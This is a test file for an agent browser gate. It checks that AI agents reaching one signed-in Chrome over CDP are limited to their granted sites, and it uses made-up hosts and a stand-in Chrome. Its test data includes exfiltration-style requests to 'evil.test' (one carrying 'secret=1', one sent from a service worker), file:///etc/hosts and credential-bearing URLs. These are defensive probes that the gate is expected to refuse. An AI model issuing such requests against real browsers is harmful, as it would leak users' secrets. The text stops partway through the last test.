// AGENT-1113 job 2: the gate, /browsers/<name>/cdp. Two real Playwright tools (one per agent) and a plain CDP client go through agentnet
// into one signed-in browser. Each agent gets only the sites of its grant; every call that is not on the list is refused; the way out
// holds for what a page does by itself. Made-up sites only (*.test on a local port). Skipped with no Chrome; the Playwright part also
// with no Playwright MCP: set PLAYWRIGHT_MCP to its cli.js (`npm i @playwright/mcp` in a folder of your own) to run it.
import { afterAll, beforeAll, expect, jest, test } from "bun:test";
import { createSocket } from "node:dgram";
import { execFileSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { request } from "node:http";
import { createServer } from "node:net";
import { tmpdir } from "node:os";
import { join, sep } from "node:path";
import type { BrowserGrants } from "./gate";
import { CdpError, type Cdp, type Launcher } from "./types";

const { Database } = await import("bun:sqlite");
(await import("../../core/db")).useDatabase(new Database(":memory:")); (await import("../store"))._reset();
const { agentByToken, createAgent } = await import("../routes");
const s = await import("./store");
const h = await import("./holder");
const w = await import("./wayout");
const g = await import("./gate");
import { realChrome } from "../../../test/real-chrome";
const { chromeLauncher } = await import("./chrome");
const { buildApp, makeFetch } = await import("../../server");

// No Chrome, or Linux with no screen (this Chrome has a window and ends at once there): the real-Chrome tests are skipped.
const chrome = process.platform === "linux" && !process.env.DISPLAY && !process.env.WAYLAND_DISPLAY ? null : realChrome(), PW = process.env.PLAYWRIGHT_MCP ?? "", pw = !!chrome && !!PW && existsSync(PW);
if (chrome && !pw) console.log("gate.test: the Playwright part is skipped; set PLAYWRIGHT_MCP to the cli.js of @playwright/mcp to run it");
const T = 60_000;
const until = async (ok: () => boolean, ms: number, what: string) => { const t = Date.now(); while (!ok()) { if (Date.now() - t > ms) throw new Error(`no ${what} in ${ms} ms`); await Bun.sleep(50); } };

// ---- made-up sites: every *.test name on one local port, told apart by the Host header ----
type Hit = { host: string; path: string; signedIn: boolean };
const hits: Hit[] = [], sess = new Map<string, { n: number }>();
const page = (t: string, b: string) => new Response(`<!doctype html><meta charset=utf-8><title>${t}</title><body>${b}`, { headers: { "content-type": "text/html" } });
const go = (l: string, c?: string[]) => { const hd = new Headers({ location: l }); for (const x of c ?? []) hd.append("set-cookie", x); return new Response(null, { status: 302, headers: hd }); };
const wsHits: string[] = [];
const site = Bun.serve({ port: 0, hostname: "127.0.0.1", websocket: { open(ws) { ws.send("hi"); }, message() {} }, async fetch(q, sv) {
  const host = (q.headers.get("host") ?? "").split(":")[0]!, u = new URL(q.url), sid = /(?:^|; )sid=([a-f0-9]+)/.exec(q.headers.get("cookie") ?? "")?.[1], user = sid ? sess.get(sid) : undefined;
  hits.push({ host, path: u.pathname + u.search, signedIn: !!user });
  const who = u.searchParams.get("who") ?? "";
  if (u.pathname === "/ws") { wsHits.push(host); return sv.upgrade(q) ? undefined : new Response("no", { status: 400 }); }
  if (host === "pics.test") return new Response('<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><circle cx="10" cy="10" r="9" fill="green"/></svg>', { headers: { "content-type": "image/svg+xml" } });
  if (host === "id.test") return u.pathname === "/home" && user ? page("ID home", "signed in at id.test") : u.pathname === "/home" ? go("/authorize?back=") : page("Allow", "agentnet wants to read your mail. Allow?");
  if (host !== "shop.test") return page(host, "You should not be here.");
  if (u.pathname === "/drop") return page("Drop", "<div id=d style='width:300px;height:300px' ondragover='event.preventDefault()' ondrop=\"event.preventDefault();document.title='DROP '+event.dataTransfer.getData('text/plain')+' '+event.dataTransfer.files.length\"></div>");
  if (u.pathname === "/login" && q.method === "POST") { const id = [...crypto.getRandomValues(new Uint8Array(8))].map((x) => x.toString(16).padStart(2, "0")).join(""); sess.set(id, { n: 0 }); return go("/account", [`sid=${id}; HttpOnly; SameSite=Lax; Path=/; Max-Age=86400`, "short=1; HttpOnly; Path=/"]); }
  if (u.pathname === "/login") return page("Login", `<form method=post><button>Sign in</button></form>${u.searchParams.get("hand") ? "<script>setTimeout(()=>document.forms[0].submit(),200)</script>" : ""}`);
  if (u.pathname === "/go") return go(u.searchParams.get("to")!);
  if (u.pathname === "/blank") return page("Plain", "plain page");
  if (u.pathname === "/frame") return page("Frame", `<iframe src="${u.searchParams.get("src")}"></iframe>`);
  if (u.pathname === "/dl") return new Response("file body", { headers: { "content-type": "application/octet-stream", "content-disposition": "attachment; filename=made-up.bin" } });
  if (u.pathname === "/sw.js") return new Response("self.addEventListener('activate',e=>e.waitUntil(Promise.allSettled([fetch('http://evil.test/from-sw',{mode:'no-cors'}),fetch('http://id.test/from-sw',{mode:'no-cors'}),fetch('/from-sw-own')])));self.addEventListener('fetch',()=>{})", { headers: { "content-type": "text/javascript" } });
  if (u.pathname === "/sw.html") return page("SW", "<script>navigator.serviceWorker.register('/sw.js').then(()=>document.title='SW registered',e=>document.title='SW failed '+e.message)</script>");
  if (!user) return go("/login" + u.search);
  if (u.pathname === "/order") { user.n++; return go("/account?who=" + who); }
  return page("Account " + who, `<h1>Signed in as tester <img src=http://pics.test/a.svg></h1><p>Orders: ${user.n}</p><p>Cookie without an end date: ${/short=1/.test(q.headers.get("cookie") ?? "") ? "present" : "gone"}</p><form action=/order><input type=hidden name=who value="${who}"><button>Add order</button></form>`);
} });
/** Stands for agentnet itself and every other program on this computer. */
let localHits = 0;
const local = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch: () => { localHits++; return new Response("<title>LOCAL SERVICE</title>secret of another program", { headers: { "content-type": "text/html" } }); } });
const udp = createSocket("udp4"), udpGot: number[] = []; udp.on("message", (m) => udpGot.push(m.length));
const tcp = createServer((c) => { tcpGot++; c.destroy(); }); let tcpGot = 0;
const fakeDns: Record<string, string[]> = { "me.test": ["127.0.0.1"], "home.test": ["192.168.1.20"] };

// ---- an https page on no list of the browser (root msg 18937): a self-signed certificate made for this test, and the Chrome flag above ----
const tlsDir = mkdtempSync(join(tmpdir(), "an-tls-"));
execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", join(tlsDir, "key.pem"), "-out", join(tlsDir, "cert.pem"), "-days", "1", "-subj", "/CN=amzn.test",
  "-addext", "subjectAltName=DNS:amzn.test,IP:127.0.0.1"], { stdio: "ignore" });
const tlsSite = Bun.serve({ port: 0, hostname: "127.0.0.1", tls: { cert: readFileSync(join(tlsDir, "cert.pem")), key: readFileSync(join(tlsDir, "key.pem")) }, fetch(q) {
  const u = new URL(q.url);
  if (u.pathname === "/set") return new Response("<title>Open page</title>open", { headers: { "content-type": "text/html", "set-cookie": "ext=1; Path=/; Max-Age=600" } });
  return new Response("<title>Open page</title>open", { headers: { "content-type": "text/html" } });
} });

// ---- agents and their grants ----
let one = { id: "", token: "" }, two = { id: "", token: "" }, none = { id: "", token: "" };
const pages: Record<string, string[]> = {};
const asked: { agent: string; browser: string; address: string }[] = [];
const LIST = { sites: ["shop.test", "id.test", "localhost", "me.test", "home.test"], helpers: ["pics.test"], asks: ["id.test/authorize"] };
const grants: BrowserGrants = {
  sites: (agentId, browser) => ((browser === "work" || browser === "fake") && pages[agentId]) || null,
  reach: () => LIST,
  ask: (agent, browser, address) => { asked.push({ agent, browser, address }); },
};
const gate = g.browserGate(grants);

// ---- a stand-in Chrome for the browser "fake": no process. It records each call, fails the calls in `fail` ("method session"), and the
// test says what Chrome tells. It shows the gate's own rules for what a real Chrome does too seldom to test (a race, a refused guard). ----
const fake = { sent: [] as { method: string; params: any; sessionId?: string }[], tell: (_m: any) => {}, fail: new Set<string>(), n: 0, jar: [] as { name: string; domain: string; path: string }[] };
const fakeCdp: Cdp = {
  async send(method, params = {}, sessionId) {
    fake.sent.push({ method, params, sessionId });
    if (fake.fail.has(`${method} ${sessionId ?? ""}`)) throw new CdpError(method, { code: -32601, message: `'${method}' wasn't found` });
    if (method === "Target.createTarget") { const id = `T${++fake.n}`; queueMicrotask(() => fake.tell({ method: "Target.attachedToTarget", params: { sessionId: `G-${id}`, targetInfo: { targetId: id, type: "page", url: "about:blank" }, waitingForDebugger: true } })); return { targetId: id }; }
    if (method === "Target.attachToTarget") return { sessionId: `A-${params.targetId}` };
    if (method === "Target.createBrowserContext") return { browserContextId: "CTX-1" };
    if (method === "Network.getCookies") return { cookies: fake.jar };
    if (method === "Browser.getVersion") return { product: "Stand-in" };
    if (method === "Target.getTargets") return { targetInfos: [] };
    return {};
  },
  on(fn) { fake.tell = fn; return () => { fake.tell = () => {}; }; },
};
const launcher: Launcher = { async start(o) {
  if (!o.profile.includes(`${sep}fake${sep}`)) return chromeLauncher.start(o);
  let end!: () => void; const exited = new Promise<void>((r) => (end = r));
  return { pid: 999_998, cdp: fakeCdp, exited, quit: async () => end() };
} };
const sentOf = (from: number) => fake.sent.slice(from).map((x) => `${x.method} ${x.params?.targetId ?? x.sessionId ?? ""}`.trim());
const mf = makeFetch(buildApp(), gate); let srvHits = 0; // requests to agentnet itself other than the agents' line
const srv = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch: (q, sv) => { if (!new URL(q.url).pathname.startsWith("/browsers/")) srvHits++; return mf(q, sv); }, websocket: gate.websocket, idleTimeout: 0 });
const CDP = `ws://127.0.0.1:${srv.port}/browsers/work/cdp`, FAKE = `ws://127.0.0.1:${srv.port}/browsers/fake/cdp`;
const dir = mkdtempSync(join(tmpdir(), "an-gate-"));
let unsafe = () => {};

beforeAll(async () => {
  await new Promise<void>((r) => udp.bind(0, "127.0.0.1", () => r())); await new Promise<void>((r) => tcp.listen(0, "127.0.0.1", () => r()));
  const make = (name: string) => { const a = createAgent({ name, boss: "root", job: "t", goal: "g", by: "test" }); return { id: agentByToken(a.token)!.id, token: a.token }; };
  one = make("gate-one"); two = make("gate-two"); none = make("gate-none");
  pages[one.id] = ["shop.test"]; pages[two.id] = ["shop.test", "id.test", "localhost", "me.test", "home.test"];
  w.configureWayOut({ resolve: async (host, port) => (/\.test$/.test(host) && !fakeDns[host] ? { host: "127.0.0.1", port: port === 443 ? tlsSite.port! : site.port! } : w.publicAddress(host, port, async (n) => { const a = fakeDns[n] ?? (n === "localhost" ? ["127.0.0.1"] : null); if (!a) throw new Error("no such host"); return a; })) });
  unsafe = h.startArgs(() => ["--unsafely-treat-insecure-origin-as-secure=http://shop.test", "--ignore-certificate-errors"]); // the open https site has a self-signed certificate // the service worker test needs a secure origin
  h.configureBrowsers({ launcher }); // another test file can leave its own launcher
  rmSync(s.browsersDir(), { recursive: true, force: true });
  s.addBrowser({ name: "work" }); s.addBrowser({ name: "fake" });
});
// Each step on its own, also after a failed test: no switch, resolver, launcher or way out may stay set for the next test file.
afterAll(async () => {
  for (const f of [...agents.map((a) => () => a.stop()), () => h.endBrowsers(), () => gate.close(), () => unsafe(), () => h.configureBrowsers({ launcher: chromeLauncher }), () => w.configureWayOut({ resolve: w.publicAddress }), () => w.closeWayOut(),
    () => srv.stop(true), () => site.stop(true), () => local.stop(true), () => udp.close(), () => tcp.close(), () => rmSync(dir, { recursive: true, force: true })]) try { await f(); } catch { /* the next step still runs */ }
});

// ---- a plain CDP client, as any program with the agent's token would be ----
type Answer = { result?: Record<string, any>; error?: { message: string } };
async function raw(token: string, url = CDP) {
  const ws = new WebSocket(url, { headers: { authorization: `Bearer ${token}` } } as unknown as string[]);
  const wait = new Map<number, (a: Answer) => void>(), events: { method: string; params: any; sessionId?: string }[] = [];
  let n = 0, closed: { code: number } | null = null;
  ws.onmessage = (e) => { const m = JSON.parse(String(e.data)); if (m.id !== undefined) return wait.get(m.id)?.(m); events.push(m);
    if (m.method === "Target.attachedToTarget" && m.params.waitingForDebugger && m.params.targetInfo.openerId) ws.send(JSON.stringify({ id: ++n, method: "Runtime.runIfWaitingForDebugger", params: {}, sessionId: m.params.sessionId })); }; // a popup runs, as a tool lets it
  ws.onclose = (e) => { closed = { code: e.code }; for (const f of wait.values()) f({ error: { message: "closed" } }); };
  await new Promise<void>((ok, no) => { ws.onopen = () => ok(); ws.onerror = () => no(new Error("no connection")); });
  const send = (method: string, params: Record<string, unknown> = {}, sessionId?: string) => new Promise<Answer>((ok) => { const id = ++n; wait.set(id, ok); ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) })); });
  /** A new tab of this client, running, with its session. */
  const tab = async (url: string) => {
    const r = await send("Target.createTarget", { url: "about:blank" }); if (r.error) throw new Error(r.error.message);
    const targetId = r.result!.targetId as string;
    await until(() => events.some((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === targetId), 5000, "attached");
    const sessionId = events.find((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === targetId)!.params.sessionId as string;
    await send("Page.enable", {}, sessionId); await send("Runtime.runIfWaitingForDebugger", {}, sessionId);
    if (url !== "about:blank") await nav(sessionId, url);
    return { targetId, sessionId };
  };
  const nav = (sessionId: string, url: string) => send("Page.navigate", { url }, sessionId).then(async (a) => { await Bun.sleep(400); return a; });
  const js = async (sessionId: string, expression: string) => (await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true, userGesture: true }, sessionId)).result?.result?.value;
  return { ws, send, tab, nav, js, events, closed: () => closed, close: () => ws.close() };
}
/** The status of an upgrade request, as a program sees it before any WebSocket. */
const upgradeStatus = (path: string, auth?: string, upgrade = true) => new Promise<number>((ok) => {
  const q = request({ host: "127.0.0.1", port: srv.port, path, headers: { ...(upgrade ? { connection: "Upgrade", upgrade: "websocket", "sec-websocket-version": "13", "sec-websocket-key": "dGhlIHNhbXBsZSBub25jZQ==" } : {}), ...(auth ? { authorization: auth } : {}) } }, (r) => { r.resume(); ok(r.statusCode!); });
  q.on("upgrade", (r, sock) => { sock.destroy(); ok(r.statusCode!); }); q.on("error", () => ok(0)); q.end();
});
const hostHits = (host: string) => hits.filter((x) => x.host === host);

// ---- the agent's Playwright tool (MCP over stdio), as in the design's test ----
const agents: { stop(): Promise<void> }[] = [];
async function agent(name: string, token: string) {
  const cfg = join(dir, `${name}.json`), cwd = join(dir, name);
  writeFileSync(cfg, JSON.stringify({ browser: { cdpEndpoint: CDP, cdpHeaders: { Authorization: `Bearer ${token}` } } }), { mode: 0o600 });
  const p = Bun.spawn(["node", PW, "--config", cfg, "--caps", "storage,devtools", "--output-dir", cwd], { cwd: dir, stdin: "pipe", stdout: "pipe", stderr: "ignore", env: { ...process.env, PLAYWRIGHT_MCP_NO_USAGE_STATISTICS: "1" } });
  const wait = new Map<number, (m: any) => void>(); let id = 0;
  void (async () => { let b = ""; for await (const c of p.stdout) { b += new TextDecoder().decode(c); for (let i; (i = b.indexOf("\n")) >= 0;) { const l = b.slice(0, i); b = b.slice(i + 1); if (!l.trim()) continue; const m = JSON.parse(l);
    if (m.id !== undefined && m.method) { p.stdin.write(JSON.stringify({ jsonrpc: "2.0", id: m.id, result: m.method === "roots/list" ? { roots: [] } : {} }) + "\n"); continue; } wait.get(m.id)?.(m); } } })();
  const rpc = (method: string, params: unknown) => new Promise<any>((r) => { const n = ++id; wait.set(n, r); p.stdin.write(JSON.stringify({ jsonrpc: "2.0", id: n, method, params }) + "\n"); });
  await rpc("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name, version: "1" } }); p.stdin.write(JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) + "\n");
  const call = async (tool: string, args: Record<string, unknown> = {}) => { const m = await rpc("tools/call", { name: tool, arguments: args }); const text = (m.result?.content ?? []).map((c: any) => (c.type === "text" ? c.text : `[${c.type}]`)).join("\n") || JSON.stringify(m.error); return { ok: !m.error && !m.result?.isError, text }; };
  const a = { call, stop: async () => { p.stdin.end(); await Promise.race([p.exited, Bun.sleep(3000)]); p.kill(); await p.exited; } };
  agents.push(a); return a;
}
const refused = (x: { ok: boolean; text: string }) => !x.ok && /agentnet|ERR_BLOCKED|not allowed|not on the list/i.test(x.text);
const code = (a: Awaited<ReturnType<typeof agent>>, c: string) => a.call("browser_run_code_unsafe", { code: c });
const cdpCall = (a: Awaited<ReturnType<typeof agent>>, method: string, params: Record<string, unknown> = {}) => code(a, `async (page) => { const s = await page.context().newCDPSession(page); return await s.send('${method}', ${JSON.stringify(params)}) }`);

// ======================= the gate's own rules, with a stand-in Chrome (no Chrome needed) =======================

test("a frame that is no call (null, a list, a number, a text, very deep) ends nothing; the line still answers", async () => {
  const lost: unknown[] = [], keep = (e: unknown) => lost.push(e); process.on("unhandledRejection", keep);
  try {
    const c = await raw(one.token, FAKE);
    const deep = (n: number, open: string, close: string, mid = "") => open.repeat(n) + mid + close.repeat(n);
    for (const f of ["null", "[]", "1", '"x"', "true", "{}", '{"id":"1","method":"Browser.getVersion"}', '{"id":2,"method":null}', deep(200_000, "[", "]"),
      `{"id":3,"method":"Target.getTargets","params":${deep(100_000, '{"a":', "}", "1")}}`, `{"id":4,"method":"Runtime.evaluate","sessionId":"x","params":${deep(100_000, "[", "]")}}`]) c.ws.send(f);
    await Bun.sleep(300);
    expect((await c.send("Browser.getVersion")).result).toEqual({ product: "Stand-in" });
    expect(c.closed()).toBeNull();
    c.close();
  } finally { process.off("unhandledRejection", keep); }
  expect(lost).toEqual([]);
});

test("a popup whose opener is unknown or gone is closed and never runs; a tab with no opener (agentnet's own check page) runs", async () => {
  const c = await raw(one.token, FAKE); await c.send("Target.getTargets"); const from = fake.sent.length;
  fake.tell({ method: "Target.attachedToTarget", params: { sessionId: "G-orphan", targetInfo: { targetId: "orphan", type: "page", url: "http://id.test/", openerId: "gone" }, waitingForDebugger: true } });
  fake.tell({ method: "Target.attachedToTarget", params: { sessionId: "G-own", targetInfo: { targetId: "own", type: "page", url: "about:blank" }, waitingForDebugger: true } });
  await Bun.sleep(100);
  const sent = sentOf(from);
  expect(sent).toContain("Target.closeTarget orphan");
  expect(sent).not.toContain("Runtime.runIfWaitingForDebugger G-orphan");
  expect(sent).toContain("Runtime.runIfWaitingForDebugger G-own");
  c.close();
});

test("AGENT-1192: a service worker of an agent's tab whose session is gone is resumed, never left stopped (the browser guard holds it)", async () => {
  const c = await raw(one.token, FAKE), id = (await c.send("Target.createTarget", { url: "about:blank" })).result!.targetId as string;
  await until(() => sentOf(0).includes(`Target.attachToTarget ${id}`), 2000, "the agent's session");
  fake.fail.add("Target.setAutoAttach G-sw").add("Fetch.enable G-shared");
  const from = fake.sent.length, child = (sid: string, type: string) => fake.tell({ method: "Target.attachedToTarget", sessionId: `G-${id}`, params: { sessionId: sid, targetInfo: { targetId: sid, type, url: "https://amzn.test/sw.js" }, waitingForDebugger: true } });
  child("G-sw", "service_worker"); child("G-shared", "shared_worker");
  await Bun.sleep(100);
  const sent = sentOf(from);
  expect(sent).toContain("Runtime.runIfWaitingForDebugger G-sw");
  expect(sent).toContain("Runtime.runIfWaitingForDebugger G-shared");
  fake.fail.clear(); c.close();
});

test("a frame whose guard Chrome refuses stays stopped; a dedicated worker runs (its requests stop at its tab's guard)", async () => {
  const c = await raw(one.token, FAKE), id = (await c.send("Target.createTarget", { url: "about:blank" })).result!.targetId as string;
  await until(() => sentOf(0).includes(`Target.attachToTarget ${id}`), 2000, "the agent's session");
  fake.fail.add("Fetch.enable G-frame").add("Fetch.enable G-frame2").add("Target.setAutoAttach G-frame2").add("Fetch.enable G-worker");
  const from = fake.sent.length, child = (sid: string, type: string) => fake.tell({ method: "Target.attachedToTarget", sessionId: `G-${id}`, params: { sessionId: sid, targetInfo: { targetId: sid, type, url: "http://id.test/" }, waitingForDebugger: true } });
  child("G-frame", "iframe"); child("G-frame2", "iframe"); child("G-worker", "worker");
  await Bun.sleep(100);
  const sent = sentOf(from);
  expect(sent).not.toContain("Runtime.runIfWaitingForDebugger G-frame");
  expect(sent).not.toContain("Runtime.runIfWaitingForDebugger G-frame2");
  expect(sent).toContain("Runtime.runIfWaitingForDebugger G-worker");
  fake.fail.clear(); c.close();
});

test("only web addresses and data:, blob:, about: pass the guard; file:, chrome: and the rest never", () => {
  const agent = { sites: ["shop.test", "id.test"] }, worker = { worker: "shop.test" };
  const table: [string, boolean, { sites: string[] } | { worker: string }, string][] = [
    ["http://shop.test/a", true, agent, "go"], ["https://shop.test/a", true, agent, "go"], ["http://evil.test/", true, agent, "stop"],
    ["http://pics.test/a.svg", false, agent, "go"], ["http://pics.test/a.svg", true, agent, "stop"], ["http://id.test/authorize", true, agent, "ask"],
    ["data:text/html,x", true, agent, "go"], ["blob:http://shop.test/1-2", false, agent, "go"], ["about:blank", true, agent, "go"], ["about:srcdoc", true, agent, "go"],
    ["file:///etc/hosts", true, agent, "stop"], ["file:///etc/hosts", false, agent, "stop"], ["chrome://version", true, agent, "stop"], ["view-source:http://shop.test/", true, agent, "stop"],
    ["filesystem:http://shop.test/temporary/x", false, agent, "stop"], ["chrome-extension://abc/x.js", false, agent, "stop"], ["ftp://shop.test/x", false, agent, "stop"],
    ["javascript:1", true, agent, "stop"], ["ws://shop.test/ws", false, agent, "stop"], ["", true, agent, "stop"], ["not an address", false, agent, "stop"],
    ["http://shop.test/x", false, worker, "go"], ["http://id.test/x", false, worker, "stop"], ["http://pics.test/a", false, worker, "go"], ["file:///etc/hosts", false, worker, "stop"]];
  for (const [url, pg, who, want] of table) expect([url, pg, g.guardRule(url, pg, who, LIST)]).toEqual([url, pg, want]);
});

test("a page off every list opens in a cookie-less context; a signed-in host not granted, a private or unsafe address and a non-https address stop", () => {
  const agent = { sites: ["shop.test"] };
  const table: [string, boolean, { sites: string[] } | { worker: string }, string][] = [
    // an https page on a public host that no list names: it opens (in the cookie-less context, not the shared profile)
    ["https://www.amazon.nl/", true, agent, "open"], ["https://www.amazon.nl/nl/s?k=kaas", true, agent, "open"],
    ["https://shop.test/", true, agent, "go"], // a granted site: the agent's own profile, as today
    // a host on the browser's list that the agent is not granted: a signed-in owner account, still refused
    ["https://id.test/home", true, agent, "stop"], ["https://me.test/", true, agent, "stop"],
    // a page that is not https, or that carries a login, stops
    ["http://www.amazon.nl/", true, agent, "stop"], ["https://user:pass@www.amazon.nl/", true, agent, "stop"], ["https://owner@www.amazon.nl/", true, agent, "stop"],
    // this computer, the home network and the names that are not public stop
    ["https://localhost/", true, agent, "stop"], ["https://127.0.0.1/", true, agent, "stop"], ["https://192.168.1.1/", true, agent, "stop"],
    ["https://[::1]/", true, agent, "stop"], ["https://printer.local/", true, agent, "stop"], ["https://nas.home/", true, agent, "stop"], ["https://intranet.lan/", true, agent, "stop"],
    // a picture, a script or another request of an off-grant host is not a page: it stops (the cookie-less context is for pages)
    ["https://www.amazon.nl/logo.png", false, agent, "stop"],
  ];
  for (const [url, pg, who, want] of table) expect([url, pg, g.guardRule(url, pg, who, LIST)]).toEqual([url, pg, want]);
});

test("a page on a host that no list names opens in the agent's cookie-less context; a granted site stays in the shared profile; a tab never moves between them", async () => {
  const c = await raw(one.token, FAKE); await c.send("Target.getTargets");
  const from = fake.sent.length;
  const open = await c.send("Target.createTarget", { url: "https://www.amazon.nl/" });
  expect(open.error).toBeUndefined();
  const ctx = fake.sent.slice(from).find((x) => x.method === "Target.createBrowserContext");
  expect(ctx).toBeDefined();
  const made = fake.sent.slice(from).filter((x) => x.method === "Target.createTarget").at(-1)!;
  expect(made.params.browserContextId).toBe("CTX-1"); // the answer of Target.createBrowserContext below
  const shared = await c.send("Target.createTarget", { url: "https://shop.test/" });
  expect(shared.error).toBeUndefined();
  expect(fake.sent.slice(from).filter((x) => x.method === "Target.createTarget").at(-1)!.params.browserContextId).toBeUndefined();
  // a tab of the shared profile may not move to the cookie-less context's host, and the reverse
  const sharedSession = c.events.find((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === shared.result!.targetId)?.params.sessionId as string | undefined;
  // root (msg 18922): a blank shared tab opens an off-list page only when the profile holds no cookie for that address
  expect(sharedSession).toBeDefined(); // the assertions below always run
  {
    fake.jar = [{ name: "sid", domain: "www.amazon.nl", path: "/" }];
    // root msg 18937: a cookie of an off-list host is a left-over of an open page: it is deleted, then the page opens
    const cut = fake.sent.length;
    expect((await c.send("Page.navigate", { url: "https://www.amazon.nl/" }, sharedSession)).error).toBeUndefined();
    expect(fake.sent.slice(cut).some((x) => x.method === "Network.deleteCookies" && x.params.name === "sid")).toBe(true);
    fake.jar = [];
  }
  c.close();
});

test("a tab that holds an open page loads the public hosts of its page; a listed host, a helper or a private address never", () => {
  const table: [string, boolean][] = [
    ["https://cdn.media-amazon.com/images/a.jpg", true], ["https://www.amazon.nl/x.js", true], ["https://id.test/x", false], ["https://me.test/x", false],
    ["https://pics.test/a.svg", false], ["https://192.168.1.1/", false], ["https://localhost/", false], ["http://cdn.example.com/a.jpg", false], ["https://u:p@x.example/", false],
  ];
  for (const [url, want] of table) expect([url, g.openAllowed(url, LIST)]).toEqual([url, want]);
});

test("a tab that holds an open page stays open past HOP_MS, its init script does not throw, and its cookies go when the line closes", async () => {
  const c = await raw(one.token, FAKE); await c.send("Target.getTargets");
  const from = fake.sent.length;
  const r = await c.send("Target.createTarget", { url: "about:blank" });
  const targetId = r.result!.targetId as string;
  await until(() => c.events.some((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === targetId), 5000, "attached");
  const agentSession = c.events.find((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === targetId)!.params.sessionId as string;
  const nav = await c.send("Page.navigate", { url: "https://www.amazon.nl/" }, agentSession);
  expect(nav.error).toBeUndefined();
  // the page lands: the gate's guard hears of it, as Chrome says it
  jest.useFakeTimers();
  try {
    fake.tell({ method: "Page.frameNavigated", sessionId: `G-${targetId}`, params: { frame: { id: "main", url: "https://www.amazon.nl/" } } });
    jest.advanceTimersByTime(2 * g.HOP_MS + 500);
    await Promise.resolve();
  } finally { jest.useRealTimers(); }
  expect(fake.sent.slice(from).some((x) => x.method === "Page.navigate" && x.sessionId === `G-${targetId}` && x.params.url === "about:blank")).toBe(false);
  expect(fake.sent.slice(from).some((x) => x.method === "Target.closeTarget" && x.params.targetId === targetId)).toBe(false);
  // the agent's init script reaches Chrome as it is: no gate line in front of it that throws on this page
  const add = await c.send("Page.addScriptToEvaluateOnNewDocument", { source: "window.probe = 1" }, agentSession);
  expect(add.error).toBeUndefined();
  const sentAdd = fake.sent.filter((x) => x.method === "Page.addScriptToEvaluateOnNewDocument").at(-1)!;
  expect(sentAdd.params.source).toBe("window.probe = 1");
  // the cookies that the page left in the shared profile go when its line closes
  fake.jar = [{ name: "sid", domain: "www.amazon.nl", path: "/" }];
  const cut = fake.sent.length;
  c.close();
  await Bun.sleep(300);
  fake.jar = [];
  expect(fake.sent.slice(cut).some((x) => x.method === "Network.deleteCookies" && x.params.name === "sid")).toBe(true);
}, 20_000);

// ======================= before any browser =======================

test.skipIf(!chrome)("no token, a wrong token, the owner's token, an agent with no grant and an unknown browser get no line", async () => {
  const { readFileSync } = await import("node:fs"), { ROOT } = await import("../../core/config");
  const rootToken = readFileSync(join(ROOT, "run", "root.token"), "utf8").trim();
  expect(await upgradeStatus("/browsers/work/cdp")).toBe(403);
  expect(await upgradeStatus("/browsers/work/cdp", "Bearer nonsense")).toBe(403);
  expect(await upgradeStatus("/browsers/work/cdp", `Bearer ${rootToken}`)).toBe(403); // agents only: the owner has the window
  expect(await upgradeStatus("/browsers/work/cdp", `Bearer ${none.token}`)).toBe(403); // with no grant: refused
  expect(await upgradeStatus("/browsers/nothere/cdp", `Bearer ${one.token}`)).toBe(403); // a grant names a browser; no grant for an unknown one
  expect(await upgradeStatus("/browsers/work/cdp", `Bearer ${one.token}`, false)).toBe(426); // a plain request is no line
  expect(await upgradeStatus("/browsers/../cdp", `Bearer ${one.token}`)).not.toBe(101);
  expect(h.holderOf("work").view().state).toBe("asleep"); // nothing of this woke the browser
}, T);

test.skipIf(!chrome)("the owner's sign-in (a stand-in for job 3) goes through the way out too", async () => {
  const l = await h.holderOf("work").use("owner-test");
  const { targetId } = await l.cdp.send("Target.createTarget", { url: "http://shop.test/login?hand=1", background: true });
  await until(() => hits.some((x) => x.host === "shop.test" && x.path === "/account" && x.signedIn), 10_000, "sign-in");
  await l.cdp.send("Target.closeTarget", { targetId }); l.release();
}, T);

// ======================= part 2 and 3 of the design's test, with two real Playwright tools =======================
let A: Awaited<ReturnType<typeof agent>>, B: Awaited<ReturnType<typeof agent>>;

test.skipIf(!pw)("part 2: two agents, one sign-in, at the same time, each in its own tab", async () => {
  A = await agent("gate-one", one.token); B = await agent("gate-two", two.token);
  const [a1, b1] = await Promise.all([A.call("browser_navigate", { url: "http://shop.test/account?who=one" }), B.call("browser_navigate", { url: "http://shop.test/account?who=two" })]);
  expect(a1.text).toContain("Account one"); expect(b1.text).toContain("Account two");
  const clicks = async (x: typeof A, who: string) => { let n = 0; for (let i = 0; i < 10; i++) { const snap = await x.call("browser_snapshot"); const ref = /button "Add order"[^\n]*\[ref=(\w+)\]/.exec(snap.text)?.[1]; const c = await x.call("browser_click", { element: "Add order", ref, target: ref }); if (c.ok && new RegExp("Account " + who).test((await x.call("browser_snapshot")).text)) n++; } return n; };
  const from = hits.length, [n1, n2] = await Promise.all([clicks(A, "one"), clicks(B, "two")]);
  expect([n1, n2]).toEqual([10, 10]);
  expect(hits.slice(from).filter((x) => x.path.startsWith("/order")).length).toBe(20);
  expect(h.holderOf("work").view().agents).toEqual(["gate-one", "gate-two"]);
}, 120_000);

test.skipIf(!pw)("part 3: a site outside the list, a script's request, the helper host as a page, this computer", async () => {
  srvHits = 0;
  let x = await B.call("browser_navigate", { url: "http://evil.test/" });
  expect(refused(x) || !/should not be here/.test(x.text)).toBe(true);
  await B.call("browser_navigate", { url: "http://shop.test/account?who=two" });
  x = await B.call("browser_evaluate", { function: "async () => { try { return 'GOT ' + (await fetch('http://evil.test/?secret=1',{mode:'no-cors'})).type } catch (e) { return 'refused ' + e.message } }" });
